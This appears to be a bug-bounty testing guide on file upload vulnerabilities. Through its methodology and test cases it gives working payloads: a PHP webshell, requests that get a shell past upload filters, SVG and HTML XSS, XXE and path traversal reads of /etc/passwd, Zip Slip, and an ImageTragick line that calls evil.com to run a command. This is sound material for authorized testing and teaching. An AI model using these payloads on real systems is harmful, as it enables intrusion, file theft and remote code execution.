# File Upload Vulnerabilities

## Overview
File upload vulnerabilities arise when an application fails to properly validate uploaded files, allowing attackers to upload malicious files that can lead to XSS, RCE, SSRF, path traversal, or denial of service.

---

## Why It Happens
- Client-side type validation only (trivially bypassed)
- Server validates MIME type from `Content-Type` header (attacker-controlled)
- Extension blacklist instead of whitelist (incomplete blocklists)
- Double extension bypass (`shell.php.jpg`)
- File content not validated (magic bytes not checked)
- Uploaded files served from the same origin (XSS via SVG)
- Upload path is predictable (direct access to uploaded files)

---

## Testing Mindset
- What happens to the file after upload? Is it stored? Served back? Processed?
- If served from the same origin → XSS via SVG/HTML
- If processed by server-side library → library vulnerability (ImageMagick, FFmpeg)
- If file path is user-controlled → path traversal
- Extension filtering is almost always bypassable — try many variations
- Think about MIME confusion: browser vs server type interpretation

---

## Where To Test
- Profile avatar upload
- Document/attachment upload (tickets, messages)
- Import features (CSV, XML, JSON import)
- Media upload (images, videos, audio)
- Resume/CV upload
- File sharing features
- Backup import
- Theme/template upload (admin)
- Plugin/extension upload (admin)

---

## Testing Methodology

### Step 1 — Understand the Upload Flow
- What file types are accepted?
- Where are files stored? (URL of uploaded file)
- Is the file served from the same domain or a CDN/separate domain?
- Is the file renamed or does it keep the original name?
- What processing happens? (resizing, conversion, parsing)

### Step 2 — Test for Unrestricted Upload (Web Shell)
If the upload target is a PHP/ASP/JSP server:
```
shell.php
shell.php5
shell.php7
shell.phtml
shell.pHp  (mixed case)
shell.php.jpg  (double extension)
shell.php%00.jpg  (null byte)
shell.PHP (uppercase)
shell.php;.jpg  (semicolon)
shell.asp
shell.aspx
shell.ashx
shell.cfm
shell.cgi
```

PHP webshell:
```php
<?php system($_GET['cmd']); ?>
```

### Step 3 — Bypass Content-Type Validation
Change `Content-Type: application/octet-stream` or `image/jpeg` while keeping malicious extension:
```
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: image/jpeg

<?php system($_GET['cmd']); ?>
```

### Step 4 — Bypass Magic Bytes Check
Prepend legitimate image magic bytes before the payload:
```
GIF89a; <?php system($_GET['cmd']); ?>
```
Or modify a real image file: add PHP code at the end.

### Step 5 — XSS via SVG Upload
```xml
<svg xmlns="http://www.w3.org/2000/svg" onload="alert(document.domain)">
  <circle cx="50" cy="50" r="40"/>
</svg>
```
Upload as `.svg` — if served from the same origin, executes JS.

### Step 6 — XSS via HTML Upload
If `.html` files are accepted and served from the same origin:
```html
<script>alert(document.domain)</script>
```

### Step 7 — Path Traversal via Filename
```
../../../etc/passwd
..%2F..%2F..%2Fetc%2Fpasswd
....//....//etc/passwd
filename="../../shell.php"
```
Can you write a file outside the intended upload directory?

### Step 8 — XXE via XML/SVG Upload
Upload SVG with external entity:
```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<svg xmlns="http://www.w3.org/2000/svg">
  <text>&xxe;</text>
</svg>
```

### Step 9 — ImageMagick / FFmpeg Exploitation
If images are processed:
- **ImageMagick CVE-2016-3714 (ImageTragick):**
```
push graphic-context
viewbox 0 0 640 480
fill 'url(https://evil.com/x.jpg"|id; echo )'
pop graphic-context
```
- **FFmpeg SSRF**: crafted video file that causes server-side URL fetch

### Step 10 — Zip Slip (Archive Upload)
If ZIP/TAR files are accepted:
- Create archive with a file named `../../../../etc/crontab`
- If extracted without sanitization, file is written outside the intended directory

### Step 11 — Upload Size DoS
- Upload maximum size files repeatedly
- Zip bomb: small file that extracts to gigabytes
- Deeply nested ZIP archives

---

## Practical Test Cases

- Upload `shell.php` with `Content-Type: image/jpeg`
- Upload `shell.php.jpg` — does the server execute it as PHP?
- Upload `shell.php%00.jpg` — null byte truncation
- Upload SVG with `<svg onload="alert(document.domain)">`
- Upload HTML file with `<script>alert(1)</script>`
- Change extension to `.phtml`, `.php5`, `.phar`
- Upload XML/SVG with XXE payload → file:///etc/passwd
- Create ZIP with path traversal filename → Zip Slip
- Upload `../shell.php` as filename
- Upload 1GB file (if no size limit) — DoS?
- Double extension: `image.jpg.php`
- Case variation: `image.PHP`, `image.Php`

---

## Burp Suite Testing

- **Proxy**: intercept upload requests; modify filename and Content-Type
- **Repeater**: test different extension/MIME combinations
- **Intruder**: fuzz filename extensions from a PHP extension wordlist
- After upload, note the file URL and attempt to access it directly

---

## Automation Ideas

- `upload-scanner` Burp extension — automates file upload bypass testing
- Custom wordlist of bypass extensions: `php, php3, php4, php5, php7, phtml, phar, asp, aspx, ashx, cfm, svg, html, htm, xml, shtml`
- `exiftool` — embed payloads in image metadata

---

## Common Developer Mistakes

- Blacklist approach: blocks `.php` but not `.php5`, `.phtml`, `.phar`
- Checking `$_FILES['file']['type']` (user-controlled) instead of actual file content
- Storing uploaded files in a web-accessible directory without disabling PHP execution
- Not randomizing filenames (predictable file paths)
- Not checking magic bytes (file content signature)
- Not stripping EXIF data before re-serving images

---

## Real Bug Bounty Scenarios

- **SVG XSS**: avatar upload accepts SVG; `onload=alert(document.domain)` executes in app origin → session theft
- **PHP via double extension**: `shell.php.jpg` processed by misconfigured Apache (`AddHandler application/x-httpd-php .php`) as PHP
- **XXE via SVG**: document upload processes SVG server-side with libxml2; embedded `<!ENTITY xxe SYSTEM "file:///etc/passwd">` reads the file into an attribute that returns in response
- **Zip Slip**: bulk import feature extracts ZIP without path validation; `../../etc/cron.d/backdoor` written on server

---

## Chaining Opportunities

- **File Upload + XSS**: SVG/HTML on same origin → session theft
- **File Upload + XXE**: XML-based formats → file read / SSRF
- **File Upload + Path Traversal → RCE**: write webshell to web root
- **File Upload + SSRF**: ImageMagick/FFmpeg side-channel requests
- **File Upload + DoS**: zip bombs, huge file uploads

---

## Reporting Notes

- **Impact**: RCE if webshell; XSS if SVG on same origin; file read via XXE
- **Evidence**: screenshot of uploaded file URL with code execution output; or XSS execution
- **Severity**: P1 for RCE; P2 for stored XSS on main domain; P3 for XXE/file read; P4 for XSS on CDN subdomain
